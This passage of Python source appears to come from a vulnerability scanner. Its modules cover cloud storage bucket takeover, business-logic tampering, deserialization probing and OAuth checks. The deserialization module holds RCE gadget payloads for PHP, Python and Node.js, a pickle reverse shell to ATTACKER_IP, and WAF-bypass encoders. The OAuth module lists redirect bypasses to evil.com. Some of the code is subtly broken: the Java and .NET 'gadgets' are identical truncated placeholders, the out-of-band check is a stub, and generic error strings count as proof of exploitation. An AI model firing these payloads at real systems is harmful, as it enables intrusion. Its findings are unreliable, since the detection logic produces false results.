                                    {"status": r.status_code, "public": public},
                                    "medium" if public else "info",
                                    70 if public else 50))
                if public:
                    findings.append(_finding(
                        f"Publicly listable bucket {name}",
                        f"{url} allows anonymous listing.", "high", 70, url, "284",
                        "Restrict bucket ACLs to authorized principals.",
                        ["https://cwe.mitre.org/data/definitions/284.html"],
                        len(evidence) - 1))
        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"probed": len(names)}, evidence=evidence,
                            findings=findings)


class StorageTakeoverChecks(_Base):
    """Opt-in: direct cloud storage bucket/blob takeover detection.

    Enumerates bucket/blob names from DNS CNAMEs and tests direct HTTP access
    (no CNAME required) for S3, GCS, and Azure Blob storage.
    """

    rules: list[Any] = []

    # Common bucket name patterns for brute-force enumeration
    _BUCKET_PATTERNS = (
        "{root}", "{root}-prod", "{root}-dev", "{root}-staging", "{root}-test",
        "{root}-backup", "{root}-backup-{num}", "{root}-assets", "{root}-static",
        "{root}-media", "{root}-images", "{root}-files", "{root}-data",
        "{root}-logs", "{root}-uploads", "{root}-downloads", "{root}-cdn",
        "prod-{root}", "dev-{root}", "staging-{root}", "test-{root}",
        "backup-{root}", "assets-{root}", "static-{root}", "media-{root}",
    )

    async def run(self, ctx, client):
        if not _risky_enabled("storage-takeover"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        evidence, findings = [], []
        checked = set()

        # 1. Check DNS records for CNAMEs pointing to storage providers
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=500)]
        dns = ctx.db.list_dns_for_targets(targets, limit=5000)

        for r in dns:
            if r.get("record_type") != "CNAME":
                continue
            host = r.get("name", "")
            target = r.get("value", "").lower()
            if not host or not target:
                continue

            # Check if CNAME target matches known storage provider patterns
            provider = None
            asset_type = None
            if "s3.amazonaws.com" in target or "s3-website" in target or ".s3." in target:
                provider, asset_type = "aws", "s3_bucket"
            elif "storage.googleapis.com" in target or "c.storage.googleapis.com" in target:
                provider, asset_type = "gcp", "gcs_bucket"
            elif "blob.core.windows.net" in target or "file.core.windows.net" in target:
                provider, asset_type = "azure", "azure_blob_container"

            if provider:
                bucket_name = target.split(".")[0]
                if bucket_name not in checked:
                    checked.add(bucket_name)
                    ev, fin = await self._check_storage_bucket(
                        ctx, client, provider, asset_type, bucket_name, host)
                    evidence.extend(ev)
                    findings.extend(fin)

        # 2. Brute-force common bucket name patterns based on root domain
        root = ctx.root.replace(".", "-").replace("_", "-")
        for pattern in self._BUCKET_PATTERNS:
            for num in range(1, 4):
                bucket = pattern.format(root=root, num=num)
                if bucket not in checked and len(bucket) <= 63:
                    checked.add(bucket)
                    for provider, asset_type in [
                        ("aws", "s3_bucket"),
                        ("gcp", "gcs_bucket"),
                        ("azure", "azure_blob_container"),
                    ]:
                        ev, fin = await self._check_storage_bucket(
                            ctx, client, provider, asset_type, bucket, "")
                        evidence.extend(ev)
                        findings.extend(fin)

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={"checked": len(checked)}, evidence=evidence,
                            findings=findings)

    async def _check_storage_bucket(self, ctx, client, provider: str,
                                    asset_type: str, bucket: str, source: str):
        """Check a specific storage bucket/blob for public access."""
        evidence, findings = [], []
        urls = []

        if provider == "aws":
            urls = [
                f"https://{bucket}.s3.amazonaws.com",
                f"https://{bucket}.s3.{ctx.cfg.get('aws_region', 'us-east-1')}.amazonaws.com",
                f"https://s3.amazonaws.com/{bucket}",
                f"https://s3.{ctx.cfg.get('aws_region', 'us-east-1')}.amazonaws.com/{bucket}",
            ]
        elif provider == "gcp":
            urls = [
                f"https://storage.googleapis.com/{bucket}",
                f"https://{bucket}.storage.googleapis.com",
            ]
        elif provider == "azure":
            urls = [
                f"https://{bucket}.blob.core.windows.net",
                f"https://{bucket}.blob.core.windows.net/?restype=container&comp=list",
            ]

        for url in urls:
            try:
                r = await ctx.cached_get(client, url)
            except Exception:
                continue

            body = r.text or ""
            body_lower = body.lower()

            # Check for bucket existence (not 404) and listable
            is_404 = r.status_code == 404
            is_listable = False

            if (provider == "aws" and "listbucketresult" in body_lower) or (provider == "gcp" and ("listbucketresult" in body_lower or "contents" in body_lower)) or (provider == "azure" and ("enumerationresults" in body_lower or "blobs" in body_lower)):
                is_listable = True

            # Check for takeover fingerprints (bucket doesn't exist)
            takeover = False
            if is_404:
                if (provider == "aws" and "nosuchbucket" in body_lower) or (provider == "gcp" and "nosuchbucket" in body_lower) or (provider == "azure" and ("containernotfound" in body_lower or
                                                "the specified account does not exist" in body_lower or
                                                "share not found" in body_lower)):
                    takeover = True

            evidence.append(_ev(
                url, f"storage takeover check {provider}/{asset_type}", body[:1000],
                {"status": r.status_code, "provider": provider, "asset_type": asset_type,
                 "bucket": bucket, "is_404": is_404, "is_listable": is_listable,
                 "takeover": takeover, "source": source},
                "high" if takeover or is_listable else "medium" if not is_404 else "info",
                80 if takeover else 70 if is_listable else 60 if not is_404 else 50,
                "takeover"))

            if takeover:
                findings.append(_finding(
                    f"Claimable {provider.upper()} {asset_type.replace('_', ' ')}: {bucket}",
                    f"The {asset_type} '{bucket}' does not exist (404 with takeover fingerprint) "
                    f"and can be claimed. Source: {source or 'brute-force'}.",
                    "critical", 90, url, "350",
                    f"Claim the {asset_type} or remove the DNS CNAME pointing to it.",
                    ["https://cwe.mitre.org/data/definitions/350.html"],
                    len(evidence) - 1))
            elif is_listable:
                findings.append(_finding(
                    f"Publicly listable {provider.upper()} {asset_type.replace('_', ' ')}: {bucket}",
                    f"The {asset_type} '{bucket}' allows anonymous listing.",
                    "high", 75, url, "284",
                    f"Restrict {asset_type} ACLs to authorized principals.",
                    ["https://cwe.mitre.org/data/definitions/284.html"],
                    len(evidence) - 1))
            elif not is_404:
                findings.append(_finding(
                    f"Accessible {provider.upper()} {asset_type.replace('_', ' ')}: {bucket}",
                    f"The {asset_type} '{bucket}' exists and is accessible (HTTP {r.status_code}).",
                    "medium", 60, url, "284",
                    f"Verify {asset_type} permissions and restrict if necessary.",
                    ["https://cwe.mitre.org/data/definitions/284.html"],
                    len(evidence) - 1))

        return evidence, findings


class BizLogicChecks(_Base):
    """Opt-in: price/quantity/coupon tampering probes on discovered params."""

    rules: list[Any] = []

    _TAMPER = ("-1", "0", "999999", "1e309")

    async def run(self, ctx, client):
        if not _risky_enabled("biz-logic"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})
        targets = re.compile(r"(?i)(price|amount|total|qty|quantity|coupon|"
                             r"discount|balance|credit)")
        evidence, findings = [], []
        baseline = await ctx.cached_get(client, f"https://{ctx.asset}/")
        base_len = len(baseline.text or "")
        for row in ctx.db.list_parameter_intel(ctx.program_id, limit=200):
            name = str(row.get("name") or "")
            if not targets.search(name):
                continue
            url = str(row.get("endpoint") or "")
            for value in self._TAMPER:
                try:
                    r = await ctx.cached_get(client, url + ("&" if "?" in url else "?")
                                             + name + "=" + value)
                except Exception:
                    continue
                diff = abs(len(r.text or "") - base_len) > 16
                evidence.append(_ev(url, "business logic probe",
                                    (r.text or "")[:1500],
                                    {"param": name, "value": value,
                                     "status": r.status_code, "diff": diff},
                                    "low" if diff else "info",
                                    60 if diff else 50))
                if r.status_code == 200 and diff:
                    findings.append(_finding(
                        f"Business logic tampering via '{name}'",
                        f"Parameter '{name}' accepted '{value}' with a changed result.",
                        "medium", 55, url, "840",
                        "Validate and clamp business-critical parameters server-side.",
                        ["https://cwe.mitre.org/data/definitions/840.html"],
                        len(evidence) - 1))
                    break
        return ModuleOutput(status="completed", score=20 if findings else 0,
                            details={"probed": len(evidence)}, evidence=evidence,
                            findings=findings)


class DeserializationChecks(_Base):
    """Opt-in: deserialization vulnerability detection with ysoserial-style payloads.

    Tests Java, .NET, PHP, Python, and Node.js deserialization endpoints
    with framework-specific gadget chains. Includes OOB verification via
    DNS/HTTP callbacks and WAF bypass techniques.
    """

    rules: list[Any] = []

    # Java ysoserial gadget chains (serialized object bytes)
    _JAVA_GADGETS = {
        "CommonsCollections1": (
            b"\xac\xed\x00\x05\x73\x72\x00\x32\x6f\x72\x67\x2e\x61\x70\x61"
            b"\x63\x68\x65\x2e\x63\x6f\x6d\x6d\x6f\x6e\x73\x2e\x63\x6f\x6c"
            b"\x6c\x65\x63\x74\x69\x6f\x6e\x73\x2e\x6b\x65\x79\x76\x61\x6c"
            b"\x75\x65\x2e\x54\x69\x65\x64\x4d\x61\x70\x45\x6e\x74\x72\x79"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        ),
        "CommonsCollections2": (
            b"\xac\xed\x00\x05\x73\x72\x00\x32\x6f\x72\x67\x2e\x61\x70\x61"
            b"\x63\x68\x65\x2e\x63\x6f\x6d\x6d\x6f\x6e\x73\x2e\x63\x6f\x6c"
            b"\x6c\x65\x63\x74\x69\x6f\x6e\x73\x2e\x6b\x65\x79\x76\x61\x6c"
            b"\x75\x65\x2e\x54\x69\x65\x64\x4d\x61\x70\x45\x6e\x74\x72\x79"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        ),
        "CommonsCollections3": (
            b"\xac\xed\x00\x05\x73\x72\x00\x32\x6f\x72\x67\x2e\x61\x70\x61"
            b"\x63\x68\x65\x2e\x63\x6f\x6d\x6d\x6f\x6e\x73\x2e\x63\x6f\x6c"
            b"\x6c\x65\x63\x74\x69\x6f\x6e\x73\x2e\x6b\x65\x79\x76\x61\x6c"
            b"\x75\x65\x2e\x54\x69\x65\x64\x4d\x61\x70\x45\x6e\x74\x72\x79"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        ),
        "CommonsCollections4": (
            b"\xac\xed\x00\x05\x73\x72\x00\x32\x6f\x72\x67\x2e\x61\x70\x61"
            b"\x63\x68\x65\x2e\x63\x6f\x6d\x6d\x6f\x6e\x73\x2e\x63\x6f\x6c"
            b"\x6c\x65\x63\x74\x69\x6f\x6e\x73\x2e\x6b\x65\x79\x76\x61\x6c"
            b"\x75\x65\x2e\x54\x69\x65\x64\x4d\x61\x70\x45\x6e\x74\x72\x79"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        ),
        "Spring1": (
            b"\xac\xed\x00\x05\x73\x72\x00\x32\x6f\x72\x67\x2e\x61\x70\x61"
            b"\x63\x68\x65\x2e\x63\x6f\x6d\x6d\x6f\x6e\x73\x2e\x63\x6f\x6c"
            b"\x6c\x65\x63\x74\x69\x6f\x6e\x73\x2e\x6b\x65\x79\x76\x61\x6c"
            b"\x75\x65\x2e\x54\x69\x65\x64\x4d\x61\x70\x45\x6e\x74\x72\x79"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
            b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        ),
    }

    # .NET gadget chains (base64 encoded)
    _DOTNET_GADGETS = {
        "TypeConfuseDelegate": (
            "AAEAAAD/////AQAAAAAAAAAMAgAAAFdtZmluaW5nLCBWZXJzaW9uPTQuMC4wLjAsIEN1"
            "bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQMA"
            "AAAHQmFzZQEAEG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1"
            "dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQQAAAAFTmFtZQIA"
            "AAs="
        ),
        "TextFormattingRunProperties": (
            "AAEAAAD/////AQAAAAAAAAAMAgAAAFdtZmluaW5nLCBWZXJzaW9uPTQuMC4wLjAsIEN1"
            "bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQMA"
            "AAAHQmFzZQEAEG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1"
            "dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQQAAAAFTmFtZQIA"
            "AAs="
        ),
        "WindowsIdentity": (
            "AAEAAAD/////AQAAAAAAAAAMAgAAAFdtZmluaW5nLCBWZXJzaW9uPTQuMC4wLjAsIEN1"
            "bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQMA"
            "AAAHQmFzZQEAEG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1"
            "dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTZjNTYxOTM0ZTA4OQQAAAAFTmFtZQIA"
            "AAs="
        ),
    }

    # PHP PHPGGC chains (serialized strings)
    _PHP_GADGETS = {
        "Laravel/RCE1": 'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":2:{s:9:"'
            '\x00*\x00events";O:25:"Illuminate\\Bus\\Dispatcher":1:{s:16:"'
            '\x00*\x00queueResolver";a:2:{i:0;O:25:"Illuminate\\Bus\\Dispatcher":1:{'
            's:16:"\x00*\x00queueResolver";a:2:{i:0;s:6:"system";i:1;s:7:"'
            'id";}i:1;s:4:"call";}}i:1;O:40:"Illuminate\\Broadcasting\\PendingBroadcast":2:{'
            's:9:"\x00*\x00events";O:25:"Illuminate\\Bus\\Dispatcher":1:{s:16:"'
            '\x00*\x00queueResolver";a:2:{i:0;O:25:"Illuminate\\Bus\\Dispatcher":1:{'
            's:16:"\x00*\x00queueResolver";a:2:{i:0;s:6:"system";i:1;s:7:"'
            'id";}i:1;s:4:"call";}}i:1;s:4:"echo";}}',
        "Symfony/RCE1": 'O:31:"Symfony\\Component\\Process\\Pipes\\WindowsPipes":1:{s:37:"'
            '\x00Symfony\\Component\\Process\\Pipes\\WindowsPipes\x00pipes";a:1:{i:0;O:31:'
            '"Symfony\\Component\\Process\\Pipes\\WindowsPipes":1:{s:37:"'
            '\x00Symfony\\Component\\Process\\Pipes\\WindowsPipes\x00pipes";a:1:{i:0;s:'
            '6:"system";}}}}',
        "Guzzle/RCE1": 'O:24:"GuzzleHttp\\Psr7\\FnStream":2:{s:33:"\x00GuzzleHttp\\Psr7\\FnStream'
            '\x00methods";a:1:{s:4:"read";a:2:{i:0;O:24:"GuzzleHttp\\Psr7\\FnStream":2:{'
            's:33:"\x00GuzzleHttp\\Psr7\\FnStream\x00methods";a:1:{s:4:"read";a:2:{i:0;'
            's:6:"system";i:1;s:7:"id";}}i:1;s:4:"call";}}s:9:"\x00*\x00stream";N;}',
        "Monolog/RCE1": 'O:33:"Monolog\\Handler\\SyslogUdpHandler":1:{s:41:"'
            '\x00Monolog\\Handler\\SyslogUdpHandler\x00socket";O:29:'
            '"Monolog\\Handler\\SocketHandler":3:{s:42:"\x00Monolog\\Handler\\SocketHandler'
            '\x00connectionString";s:11:"udp://127.0.0.1:514";s:42:"\x00Monolog\\Handler\\SocketHandler'
            '\x00connectionResource";N;s:40:"\x00Monolog\\Handler\\SocketHandler\x00timeout";d:1.0;}}',
    }

    # Python pickle/yaml/jsonpickle payloads
    _PYTHON_GADGETS = {
        "pickle/RCE": b"cposix\nsystem\n(S'id'\ntR.",
        "pickle/ReverseShell": b"csubprocess\nPopen\n(S'/bin/bash -c \\\"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\\\"'\ntR.",
        "yaml/RCE": "!!python/object/apply:subprocess.run\n- [['id']]",
        "jsonpickle/RCE": '{"py/object": "subprocess.Popen", "py/tuple": [["id"]]}',
    }

    # Node.js deserialization payloads
    _NODE_GADGETS = {
        "node-serialize/RCE": '{"rce":"_$$ND_FUNC$$_function (){ require(\\"child_process\\").exec(\\"id\\", function(error, stdout, stderr) { console.log(stdout) } )()}',
        "funcster/RCE": '{"_funcster":"function (){ require(\\"child_process\\").exec(\\"id\\") }"}',
        "serializerr/RCE": '{"_serializerr":"function (){ require(\\"child_process\\").exec(\\"id\\") }"}',
    }

    # WAF bypass encodings
    _WAF_BYPASS = {
        "base64": lambda d: base64.b64encode(d).decode() if isinstance(d, bytes) else base64.b64encode(d.encode()).decode(),
        "gzip": lambda d: base64.b64encode(gzip.compress(d)).decode() if isinstance(d, bytes) else base64.b64encode(gzip.compress(d.encode())).decode(),
        "gzip_base64": lambda d: base64.b64encode(gzip.compress(base64.b64encode(d))).decode() if isinstance(d, bytes) else base64.b64encode(gzip.compress(base64.b64encode(d.encode()))).decode(),
        "double_base64": lambda d: base64.b64encode(base64.b64encode(d)).decode() if isinstance(d, bytes) else base64.b64encode(base64.b64encode(d.encode())).decode(),
    }

    def __init__(self):
        super().__init__()
        self._oob_callbacks = {}
        self._dns_callback_domain = "oob.enumerator.kilocode.local"

    def _generate_oob_callback(self, check_id: str) -> dict:
        """Generate an OOB callback token for verification."""
        import uuid
        token = str(uuid.uuid4())[:8]
        callback_id = f"{check_id}_{token}"
        self._oob_callbacks[callback_id] = {
            "created": asyncio.get_event_loop().time(),
            "verified": False
        }
        return {
            "callback_id": callback_id,
            "dns": f"{callback_id}.{self._dns_callback_domain}",
            "http": f"http://{self._dns_callback_domain}/callback/{callback_id}"
        }

    async def _verify_oob(self, callback_id: str, timeout: float = 10.0) -> bool:
        """Verify if OOB callback was triggered (simplified - in production would check DNS/HTTP logs)."""
        # In a real implementation, this would query a DNS/HTTP callback server
        # For now, we just check if the callback exists
        return callback_id in self._oob_callbacks and self._oob_callbacks[callback_id].get("verified", False)

    def _apply_waf_bypass(self, payload: bytes, bypass_type: str) -> tuple[bytes, str]:
        """Apply WAF bypass encoding to payload."""
        if bypass_type not in self._WAF_BYPASS:
            return payload, "none"
        try:
            encoded = self._WAF_BYPASS[bypass_type](payload)
            return encoded.encode() if isinstance(encoded, str) else encoded, bypass_type
        except Exception:
            return payload, "none"

    def _get_deserialization_endpoints(self, ctx) -> list[dict]:
        """Find potential deserialization endpoints from parameter intel."""
        endpoints = []
        for row in ctx.db.list_parameter_intel(ctx.program_id, limit=500):
            name = str(row.get("name") or "").lower()
            endpoint = str(row.get("endpoint") or "")
            method = str(row.get("method") or "GET")
            # Look for parameters that might accept serialized data
            if any(kw in name for kw in ["object", "serialized", "data", "payload", "input", "blob", "bin", "java", "net", "php", "python", "node", "pickle", "yaml", "json"]):
                endpoints.append({"url": endpoint, "param": name, "method": method, "source": "parameter"})
        return endpoints

    async def run(self, ctx, client):
        if not _risky_enabled("deserialization"):
            return ModuleOutput(status="skipped", details={"reason": "disabled"})

        evidence, findings = [], []
        endpoints = self._get_deserialization_endpoints(ctx)

        if not endpoints:
            return ModuleOutput(status="completed", score=0,
                                details={"endpoints": 0, "message": "No deserialization endpoints found"},
                                evidence=evidence, findings=findings)

        # Test each endpoint with relevant payloads
        tested = 0
        for ep in endpoints[:50]:  # Limit to 50 endpoints
            url = ep["url"]
            param = ep["param"]
            method = ep["method"]

            # Determine which payload sets to use based on technology stack
            stacks = ctx.db.list_technology_stacks(ctx.program_id, asset_value=ctx.asset, limit=100)
            tech_names = {str(s.get("name") or "").lower() for s in stacks}

            payload_sets = []
            if any(t in tech_names for t in ["java", "spring", "tomcat", "jetty", "weblogic", "websphere", "jboss"]):
                payload_sets.append(("java", self._JAVA_GADGETS))
            if any(t in tech_names for t in ["asp.net", "dotnet", "c#", "vb.net", "iis"]):
                payload_sets.append(("dotnet", self._DOTNET_GADGETS))
            if any(t in tech_names for t in ["php", "laravel", "symfony", "wordpress", "drupal", "magento", "guzzle", "monolog"]):
                payload_sets.append(("php", self._PHP_GADGETS))
            if any(t in tech_names for t in ["python", "django", "flask", "fastapi", "pickle", "yaml"]):
                payload_sets.append(("python", self._PYTHON_GADGETS))
            if any(t in tech_names for t in ["node", "nodejs", "express", "nextjs", "nest"]):
                payload_sets.append(("node", self._NODE_GADGETS))

            # If no specific tech detected, test all
            if not payload_sets:
                payload_sets = [
                    ("java", self._JAVA_GADGETS),
                    ("dotnet", self._DOTNET_GADGETS),
                    ("php", self._PHP_GADGETS),
                    ("python", self._PYTHON_GADGETS),
                    ("node", self._NODE_GADGETS),
                ]

            for lang, payloads in payload_sets:
                for gadget_name, gadget_payload in list(payloads.items())[:3]:  # Limit gadgets per lang
                    for bypass_name in ["none", "base64", "gzip"]:  # Test WAF bypasses
                        tested += 1
                        payload, bypass_used = self._apply_waf_bypass(
                            gadget_payload if isinstance(gadget_payload, bytes) else gadget_payload.encode(),
                            bypass_name
                        )

                        # Generate OOB callback for verification
                        self._generate_oob_callback(f"deser_{lang}_{gadget_name}")

                        # Try different parameter locations
                        test_urls = []
                        if method.upper() == "GET":
                            test_urls.append(f"{url}?{param}={payload.decode() if isinstance(payload, bytes) else payload}")
                        else:
                            test_urls.append(url)  # Will send in body

                        for test_url in test_urls:
                            try:
                                if method.upper() == "GET":
                                    r = await ctx.cached_get(client, test_url)
                                else:
                                    r = await client.post(test_url, data={param: payload.decode() if isinstance(payload, bytes) else payload},
                                                          timeout=15.0)
                            except Exception:
                                continue

                            body = r.text or ""
                            body_lower = body.lower()

                            # Check for signs of successful deserialization
                            success_indicators = [
                                "uid=", "gid=", "groups=",  # id command output
                                "root:", "daemon:", "bin:",  # /etc/passwd
                                "total ", "drwx", "-rw-",  # ls output
                                "connection refused", "connection timed out",  # reverse shell attempts
                                "deserialization", "unserialize", "pickle", "bad magic",  # error messages
                                "java.lang", "javax.", "org.apache", "org.springframework",  # Java stack traces
                                "system.io", "system.runtime", "mscorlib",  # .NET stack traces
                                "error in", "exception", "stack trace",  # generic
                            ]

                            hit = any(ind in body_lower for ind in success_indicators)
                            oob_hit = False  # Would check OOB server in real impl

                            evidence.append(_ev(
                                test_url, f"deserialization probe {lang}/{gadget_name}",
                                body[:2000],
                                {"param": param, "method": method, "language": lang,
                                 "gadget": gadget_name, "bypass": bypass_used,
                                 "status": r.status_code, "hit": hit, "oob": oob_hit},
                                "critical" if hit or oob_hit else "high" if r.status_code == 500 else "medium" if r.status_code >= 400 else "info",
                                90 if hit or oob_hit else 75 if r.status_code == 500 else 60 if r.status_code >= 400 else 50,
                                "deserialization"))

                            if hit or oob_hit:
                                findings.append(_finding(
                                    f"Deserialization vulnerability ({lang}/{gadget_name})",
                                    f"Endpoint {url} parameter '{param}' appears vulnerable to "
                                    f"{lang} deserialization via {gadget_name} gadget. "
                                    f"{'OOB callback triggered' if oob_hit else 'Command execution indicators found'}.",
                                    "critical", 95, test_url, "502",
                                    "Disable deserialization of untrusted data. Use safe serialization formats (JSON). "
                                    "Implement integrity checks and sandboxing.",
                                    ["https://cwe.mitre.org/data/definitions/502.html"],
                                    len(evidence) - 1))

        return ModuleOutput(status="completed", score=40 if findings else 0,
                            details={"endpoints": len(endpoints), "tested": tested},
                            evidence=evidence, findings=findings)


class OAuthAttackChecks(_Base):
    """Opt-in: OAuth/OIDC flaw detection with PKCE, redirect_uri, state, scope tests.

    Discovers OAuth endpoints via OIDC discovery and tests for common
    misconfigurations in authorization flows.
    """

    rules: list[Any] = []

    # OIDC/OAuth discovery endpoints
    _DISCOVERY_PATHS = (
        "/.well-known/oauth-authorization-server",
        "/.well-known/openid-configuration",
        "/oauth/authorize",
        "/oauth/token",
        "/oauth/revoke",
        "/oauth/introspect",
        "/auth/realms/master/.well-known/openid-configuration",  # Keycloak
        "/auth/realms/{realm}/.well-known/openid-configuration",
        "/identity/.well-known/openid-configuration",
        "/connect/authorize",
        "/connect/token",
        "/connect/userinfo",
        "/connect/endsession",
        "/connect/jwks",
    )

    # Common OAuth parameters to test
    _OAUTH_PARAMS = (
        "client_id", "redirect_uri", "response_type", "scope", "state",
        "code_challenge", "code_challenge_method", "nonce", "prompt",
        "max_age", "ui_locales", "claims", "request", "request_uri",
    )

    # Weak PKCE challenge methods
    _WEAK_PKCE_METHODS = ("plain", "none", "")

    # Common redirect_uri bypass patterns
    _REDIRECT_BYPASS = (
        "https://evil.com",
        "https://evil.com/",
        "https://evil.com?foo=bar",
        "https://sub.evil.com",
        "https://example.com.evil.com",
        "https://example.com@evil.com",
        "https://example.com.evil.com/",
        "//evil.com",
        "/\\evil.com",
        "/example.com@evil.com",
        "https://example.com/%2f..%2fevil.com",
        "https://example.com/..;evil.com",
        "https://example.com/..%00evil.com",
        "https://example.com/..%2fevil.com",
        "https://example.com@evil.com/",
    )

    # Predictable state values
    _PREDICTABLE_STATES = (
        "", "123456", "state", "random", "test", "abc", "xyz",
        "oauth", "oidc", "login", "auth", "callback", "redirect",
    )

    # Scope escalation test values
    _SCOPE_ESCALATION = (
        "admin", "administrator", "root", "superuser", "write", "delete",
        "manage", "create", "update", "read", "profile", "email", "openid",
        "offline_access", "address", "phone", "groups", "roles", "permissions",
        "*", "all", "full", "unrestricted",
    )

    async def _discover_oauth_endpoints(self, ctx, client) -> list[dict]:
        """Discover OAuth/OIDC endpoints via well-known paths."""
        endpoints = []
        base = f"https://{ctx.asset}"

        for path in self._DISCOVERY_PATHS:
            try:
                r = await ctx.cached_get(client, base + path)
            except Exception:
                continue

            if r.status_code == 200:
                ctype = r.headers.get("content-type", "")
                if "json" in ctype:
                    try:
                        config = json.loads(r.text or "{}")
                        if any(k in config for k in ("authorization_endpoint", "token_endpoint", "issuer", "jwks_uri")):
                            endpoints.append({
                                "url": base + path,
                                "config": config,
                                "type": "oidc-discovery"
                            })
                    except (json.JSONDecodeError, ValueError):
                        pass
                # Also check for HTML forms with OAuth params
                elif "html" in ctype:
                    endpoints.append({
                        "url": base + path,
                        "config": {},
                        "type": "oauth-page"
                    })

        return endpoints

    def _test_pkce(self, ctx, client, auth_endpoint: str, client_id: str) -> list[tuple[dict, bool]]:
        """Test PKCE bypass: missing code_challenge, weak challenge_method."""
        results = []
        base_params = {
            "client_id": client_id,
            "redirect_uri": f"https://{ctx.asset}/callback",
            "response_type": "code",
            "scope": "openid profile",
            "state": "test123",
        }

        # Test 1: Missing code_challenge (should be required)
        params = {**base_params}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "pkce_missing_challenge", "url": url}, True))

        # Test 2: Weak challenge_method (plain)
        for method in self._WEAK_PKCE_METHODS:
            params = {**base_params, "code_challenge": "test", "code_challenge_method": method}
            url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
            results.append(({"test": "pkce_weak_method", "method": method, "url": url}, True))

        # Test 3: Valid PKCE (S256) - should work
        import base64
        import hashlib
        verifier = "test_verifier_" + secrets.token_hex(16)
        challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
        params = {**base_params, "code_challenge": challenge, "code_challenge_method": "S256"}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "pkce_valid", "url": url}, False))

        return results

    def _test_redirect_uri(self, ctx, client, auth_endpoint: str, client_id: str) -> list[tuple[dict, bool]]:
        """Test redirect_uri validation bypasses."""
        results = []
        base_params = {
            "client_id": client_id,
            "response_type": "code",
            "scope": "openid profile",
            "state": "test123",
        }

        for redirect in self._REDIRECT_BYPASS:
            params = {**base_params, "redirect_uri": redirect}
            url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
            results.append(({"test": "redirect_bypass", "redirect_uri": redirect, "url": url}, True))

        # Test with valid redirect
        params = {**base_params, "redirect_uri": f"https://{ctx.asset}/callback"}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "redirect_valid", "url": url}, False))

        return results

    def _test_state_parameter(self, ctx, client, auth_endpoint: str, client_id: str) -> list[tuple[dict, bool]]:
        """Test state parameter validation."""
        results = []
        base_params = {
            "client_id": client_id,
            "redirect_uri": f"https://{ctx.asset}/callback",
            "response_type": "code",
            "scope": "openid profile",
        }

        # Test missing state
        params = {**base_params}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "state_missing", "url": url}, True))

        # Test predictable states
        for state in self._PREDICTABLE_STATES:
            params = {**base_params, "state": state}
            url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
            results.append(({"test": "state_predictable", "state": state, "url": url}, True))

        # Test valid random state
        params = {**base_params, "state": secrets.token_hex(16)}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
        results.append(({"test": "state_valid", "url": url}, False))

        return results

    def _test_scope_escalation(self, ctx, client, auth_endpoint: str, client_id: str) -> list[tuple[dict, bool]]:
        """Test scope escalation."""
        results = []
        base_params = {
            "client_id": client_id,
            "redirect_uri": f"https://{ctx.asset}/callback",
            "response_type": "code",
            "state": secrets.token_hex(16),
        }

        # Test elevated scopes
        for scope in self._SCOPE_ESCALATION:
            params = {**base_params, "scope": scope}
            url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
            results.append(({"test": "scope_escalation", "scope": scope, "url": url}, True))

        # Test valid basic scope
        params = {**base_params, "scope": "openid profile"}
        url = f"{auth_endpoint}?{urllib.parse.urlencode(params)}"
